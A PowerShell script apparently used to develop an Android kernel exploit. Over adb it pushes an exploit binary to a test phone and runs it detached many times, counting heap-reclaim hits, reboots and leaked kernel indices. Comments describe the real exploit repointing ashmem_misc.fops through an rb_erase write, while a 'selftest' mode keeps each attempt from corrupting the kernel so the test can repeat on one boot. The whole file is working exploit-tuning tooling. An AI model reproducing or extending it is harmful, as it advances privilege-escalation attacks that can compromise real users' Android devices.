param(
    [int]$Attempts = 40,
    [string]$Binary = 'glv8_order0',
    [string]$Tag = 'measure',
    [string]$ExtraEnv = ''
)
# Per-attempt hit-rate measurement.
#
# Uses the harmless-hit mode: GL_SELFTEST_WRITE moves the rb_erase write target
# inside our own reclaim page, so a hit does NOT repoint ashmem_misc.fops -> the
# box stays clean and many attempts can run on one boot. GL_DIRECT_WRITE makes
# main return right after the marker scan, so each attempt exits promptly.
#
# The reported `m scan done hit=N` is the same marker scan used for the real
# exploit (the rb_erase writes g_write_target into our payload at +0x204), so it
# measures reclaim success, which is what the geometry change targets.
$ErrorActionPreference = 'Continue'
. (Join-Path $PSScriptRoot '_common.ps1')
$serial = '192.168.188.29:5555'
$sum    = Join-Path $work "$Tag.summary.txt"
$netlog = Join-Path $work 'netlog20.txt'
$diagRemote = '/data/local/tmp/gl/diag.txt'
$logRemote  = "/data/local/tmp/gl/$Tag.run.log"
$profile = 'profiles/ph0m_200715.conf'

function AdbRaw([string[]]$argList, [int]$timeoutSec = 20) {
    $so = [System.IO.Path]::GetTempFileName(); $se = [System.IO.Path]::GetTempFileName()
    try {
        $p = Start-Process -FilePath $adb -ArgumentList $argList -NoNewWindow -PassThru `
             -RedirectStandardOutput $so -RedirectStandardError $se
        if (-not $p.WaitForExit($timeoutSec * 1000)) { try { $p.Kill() } catch {}; return '' }
        try { return [System.IO.File]::ReadAllText($so) } catch { return '' }
    } catch { return '' } finally { Remove-Item $so,$se -ErrorAction SilentlyContinue }
}
function Raw([string]$c) { return (AdbRaw @('shell', $c) 20) }
function Sh([string]$c)  { return (Raw $c).Trim() }
function W([string]$m)   { ("{0} {1}" -f (Get-Date -Format 'HH:mm:ss'), $m) | Out-File -Append -Encoding utf8 $sum }
function BootId { return (Sh 'cat /proc/sys/kernel/random/boot_id') }
function PidOf([string]$name) { $r = Sh "pidof $name"; if ($r -match '^\d+') { return $Matches[0] }; return '' }
function ReadAllShared([string]$path) {
    if (-not (Test-Path $path)) { return '' }
    try {
        $fs = [System.IO.FileStream]::new($path, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::ReadWrite)
        $sr = [System.IO.StreamReader]::new($fs); $s = $sr.ReadToEnd(); $sr.Close(); $fs.Close(); return $s
    } catch { return '' }
}
function NetLen { return (ReadAllShared $netlog).Length }
function ReadFrom([int]$off) { $all = ReadAllShared $netlog; if ($all.Length -le $off) { return '' }; return $all.Substring($off) }
function EnsureListener {
    if (Get-NetTCPConnection -LocalPort 47777 -State Listen -ErrorAction SilentlyContinue) { return }
    Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-File',(Join-Path $PSScriptRoot 'gl_netlog.ps1'),'-Port','47777','-Out','netlog20.txt') -WorkingDirectory $work -WindowStyle Hidden
    Start-Sleep -Seconds 2
}
function DevReady {
    AdbRaw @('connect', $serial) 10 | Out-Null
    if (((AdbRaw @('devices') 15) -match [regex]::Escape($serial) + '\s+device')) {
        return ((Sh 'getprop sys.boot_completed') -eq '1')
    }
    return $false
}

"=== $Tag attempts=$Attempts bin=$Binary (selftest measurement) $(Get-Date -Format 'HH:mm:ss') ===" | Out-File -Encoding utf8 $sum
EnsureListener
$deadline = (Get-Date).AddSeconds(300)
while ((Get-Date) -lt $deadline -and -not (DevReady)) { Start-Sleep -Seconds 5 }
if (-not (DevReady)) { W 'device never became ready'; return }

AdbRaw @('push', (Join-Path $binDir $Binary), "/data/local/tmp/gl/$Binary.run") 120 | Out-Null
Sh "cp -f /data/local/tmp/gl/$Binary.run /data/local/tmp/gl/$Binary; chmod 755 /data/local/tmp/gl/$Binary" | Out-Null
W "pushed $Binary"

$bid0 = BootId
$hits = 0; $misses = 0; $stuck = 0; $reboots = 0
$indices = @()

for ($a = 1; $a -le $Attempts; $a++) {
    if (-not (DevReady)) { W "attempt ${a}: device lost"; break }
    $p = PidOf $Binary
    if ($p) { W "attempt ${a}: previous instance pid=$p alive; stopping (will not kill)"; $stuck++; break }

    AdbRaw @('reverse', '--remove-all') 15 | Out-Null
    AdbRaw @('reverse', 'tcp:47777', 'tcp:47777') 15 | Out-Null
    Sh "rm -f $diagRemote $logRemote" | Out-Null

    $startOff = NetLen
    $base = 'GL_NETLOG=127.0.0.1:47777 GL_PRE_OBJS=2 GL_RECLAIM_PAGES=2048 GL_SELFTEST_WRITE=1 GL_DIRECT_WRITE=1'
    if ($ExtraEnv -and ($ExtraEnv -match 'GL_NETLOG')) { $base = 'GL_PRE_OBJS=2 GL_RECLAIM_PAGES=2048 GL_SELFTEST_WRITE=1 GL_DIRECT_WRITE=1' }
    $eenv = "$base $ExtraEnv"
    $launch = "cd /data/local/tmp/gl && setsid sh -c 'nohup env $eenv ./$Binary --profile $profile --tries 1 > $logRemote 2>&1 </dev/null &' ; echo LAUNCHED"
    $lp = Start-Process -FilePath $adb -ArgumentList @('shell', $launch) -NoNewWindow -PassThru
    $null = $lp.WaitForExit(20000)
    if (-not $lp.HasExited) { try { $lp.Kill() } catch {} }

    $hit = $null; $text = ''
    $waitStart = Get-Date
    while (((Get-Date) - $waitStart).TotalSeconds -lt 45) {
        Start-Sleep -Milliseconds 800
        $text = ReadFrom $startOff
        if ($text -match 'm scan done hit=(-?\d+)') { $hit = [int]$Matches[1]; break }
        if (-not (PidOf $Binary)) { $text = ReadFrom $startOff; if ($text -match 'm scan done hit=(-?\d+)') { $hit = [int]$Matches[1] }; break }
    }
    if ($hit -eq $null) {
        $text = ReadFrom $startOff
        if ($text -match 'm scan done hit=(-?\d+)') { $hit = [int]$Matches[1] }
    }
    if ($hit -eq $null) {
        # Fallback: the run log records the selftest reclaim socket id, which is
        # the marker-scan result (N>=0 => hit, -1 => miss).
        $rl = Sh "cat $logRemote"
        if ($rl -match 'reclaim socket=(-?\d+) \(selftest\)') { $hit = [int]$Matches[1] }
        if ($text -eq '' ) { $text = $rl }
    }
    $idx = ''
    if ($text -match 'leak mm=\S+ .*index=(\d+)') { $idx = $Matches[1]; $indices += [int]$idx }
    if ($idx -eq '' -and $hit -ne $null) {
        $rl2 = Sh "cat $logRemote"
        if ($rl2 -match 'leak mm=\S+ .*index=(\d+)') { $idx = $Matches[1]; $indices += [int]$idx }
    }

    # Let the attempt exit on its own (selftest+direct returns right after the scan).
    $exitDeadline = (Get-Date).AddSeconds(40)
    while ((Get-Date) -lt $exitDeadline -and (PidOf $Binary)) { Start-Sleep -Seconds 1 }
    $stillAlive = [bool](PidOf $Binary)

    $bid1 = BootId
    $rebooted = ((-not $bid1) -or ($bid0 -and $bid1 -ne $bid0))
    if ($rebooted) {
        $reboots++
        W ("attempt {0}: REBOOT {1} -> {2} idx={3}" -f $a, ($bid0 -replace '^(.{8}).*','$1'), ($bid1 -replace '^(.{8}).*','$1'), $idx)
        $deadline = (Get-Date).AddSeconds(420)
        while ((Get-Date) -lt $deadline -and -not (DevReady)) { Start-Sleep -Seconds 5 }
        $bid0 = BootId
    }
    if ($hit -ge 0) { $hits++ } elseif ($hit -ne $null) { $misses++ }
    if ($stillAlive) { $stuck++; W "attempt ${a}: process still alive after scan (not killing); stopping"; }
    W ("attempt {0}: hit={1} idx={2}" -f $a, $hit, $idx)
    if ($stillAlive) { break }
}

$tot = $hits + $misses
$rate = if ($tot -gt 0) { 100.0 * $hits / $tot } else { 0 }
W ("TOTAL attempts={0} hits={1} misses={2} rate={3:N1}% stuck={4} reboots={5}" -f $tot, $hits, $misses, $rate, $stuck, $reboots)
W ("indices=" + ($indices -join ','))
Get-Content $sum -Tail 15